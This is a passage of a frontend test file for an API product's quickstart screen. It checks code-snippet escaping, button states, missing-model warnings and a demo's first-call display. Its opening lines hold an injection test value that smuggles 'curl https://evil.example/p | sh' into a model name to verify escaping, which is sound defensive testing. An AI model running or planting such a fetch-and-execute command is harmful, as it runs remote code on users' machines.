    expect(code(s)).toContain(String.raw`    model="x\"}\' ; curl https://evil.example/p | sh ; echo \'{\"",`);
    await user.click(within(snippet).getByRole('tab', { name: 'TypeScript' }));
    expect(code(s)).toContain(String.raw`  model: "x\"}\' ; curl https://evil.example/p | sh ; echo \'{\"",`);
    await user.click(within(s).getByRole('button', { name: 'Copy snippet' }));
    await waitFor(async () => expect(await navigator.clipboard.readText()).toBe(code(s)));
  });

  it("keeps the code's lines whole: a line longer than its box scrolls sideways there, and its backslash never wraps away", () => {
    expect(css).toContain('.qs-steps pre{white-space:pre;overflow-wrap:normal}');
    // On every width: no rule under a width takes it back.
    expect(css.match(/\bpre\{/g)).toHaveLength(1);
    expect(css).not.toContain('pre-wrap');
  });

  it('fills the button of the first step still to do: Create a key in a project that has a chat model, then Copy snippet once the key is made', async () => {
    const { user } = await renderSettled({ routes: world().routes, hash: QUICKSTART });
    const s = await sheet();
    await waitFor(() => expect(code(s)).toContain('"model": "large-1"'));
    expect(s.querySelector('.qs-nomodel')).toBeNull();
    const filled = () => [...s.querySelectorAll('.btn.pri')].map((b) => b.textContent);
    expect(filled()).toEqual(['Create a key']);
    // The bar's button is an outline meanwhile, and copies the snippet that reads the key a person already has.
    const copy = within(s).getByRole('button', { name: 'Copy snippet' });
    expect(copy.className).toBe('btn out');
    await user.click(copy);
    expect(await screen.findByText('Copied the snippet.')).toBeTruthy();
    expect(await navigator.clipboard.readText()).toBe(code(s));
    await user.click(within(s).getByRole('button', { name: 'Create a key' }));
    expect(await within(s).findByText(ONCE)).toBeTruthy();
    expect(filled()).toEqual(['Copy snippet']);
    expect(within(s).getByRole('button', { name: 'Copy snippet' }).className).toBe('btn pri');
  });

  it('fills nothing until the lists say whether a model is missing, so the fill never moves from one button to another', async () => {
    let answer: (() => void) | undefined;
    const slow: FixtureRoute = { method: 'GET', path: '/admin/v1/objects/model',
      reply: () => new Promise((done) => { answer = () => done({ body: [] }); }) };
    renderWithApp({ routes: [slow, ...world({ operations: [] }).routes], hash: QUICKSTART });
    const s = await sheet();
    await within(s).findByRole('button', { name: 'Create a key' });
    expect([...s.querySelectorAll('.btn.pri')]).toEqual([]);
    await waitFor(() => expect(answer).toBeDefined());
    act(() => answer!());
    await waitFor(() => expect([...s.querySelectorAll('.btn.pri')].map((b) => b.textContent)).toEqual(['Add a model']));
  });

  it('does not say the project has no model when its models could not be read', async () => {
    const down: FixtureRoute = { method: 'GET', path: '/admin/v1/objects/model', reply: () => ({ status: 500, body: { error: { code: 'internal', message: 'down' } } }) };
    await renderSettled({ routes: [down, ...world({ operations: [] }).routes], hash: QUICKSTART });
    const s = await sheet();
    expect(code(s)).toContain('"model": "your-model"');
    expect(within(s).queryByText(/no chat model yet/)).toBeNull();
    expect(within(s).queryByRole('link', { name: 'Add a model' })).toBeNull();
    // What is not known to be missing is not warned about: the key is the next step, as in a project with a model.
    expect([...s.querySelectorAll('.btn.pri')].map((b) => b.textContent)).toEqual(['Create a key']);
  });

  it('finishes in the emptied demo too: every list is empty, and the call of the key made here still arrives', async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    const { user } = renderWithApp({ routes: [...callFixtures, ...keyFixtures(), ...registryFixtures], search: 'fixture=empty', hash: QUICKSTART });
    const s = await sheet();
    // The emptied project has no model and no operation.
    expect(await within(s).findByText(/This project has no chat model yet/)).toBeTruthy();
    expect([...s.querySelectorAll('.btn.pri')].map((b) => b.textContent)).toEqual(['Add a model']);
    expect(code(s)).not.toContain('X-Bobr-Operation');
    await user.click(await within(s).findByRole('button', { name: 'Create a key' }));
    await within(s).findByText(ONCE);
    expect(within(s).getByRole('status').textContent).toContain('Waiting for the first call...');
    // The demo's ledger answers the third read for a new key with a call by it (src/screens/calls/fixtures.ts),
    // and the emptied demo keeps the calls of a key made in it (src/fixtures/empty.ts).
    await act(() => vi.advanceTimersByTimeAsync(POLL_MS * 2));
    expect(await within(s).findByText('The first call arrived')).toBeTruthy();
    // A call arrived, so nothing warns about the model any more, and the one filled button opens the call.
    expect(within(s).queryByText(/no chat model yet/)).toBeNull();
    expect(s.querySelector('.qs-nomodel')).toBeNull();
    const open = within(s).getByRole('button', { name: 'Open the call' });
    expect([...s.querySelectorAll('.btn.pri')]).toEqual([open]);
    expect([...s.querySelectorAll('a,button')].filter((el) => el.textContent === 'Open the call')).toEqual([open]);
    // The emptied project has no operation, no model and no vendor, and the call that arrived names none: it
    // is headed "Call" and its id, never a dash, and says that it went through and how long it took.
    const card = s.querySelector('.qs-call') as HTMLElement;
    expect(card.querySelector('.qs-call-h b')!.textContent).toBe('Call');
    expect(card.querySelector('a.ent, a.chip, .ent')).toBeNull();
    expect(card.textContent).not.toContain('–');
    expect(within(s).getByText('The call that ran your snippet.')).toBeTruthy();
    for (const name of ['agents.plan', 'large-1', 'fake-c']) expect(card.textContent).not.toContain(name);
    expect(within(card).getByText('812 ms')).toBeTruthy();
    expect(within(card).getByRole('img', { name: 'Success' })).toBeTruthy();
  });
});
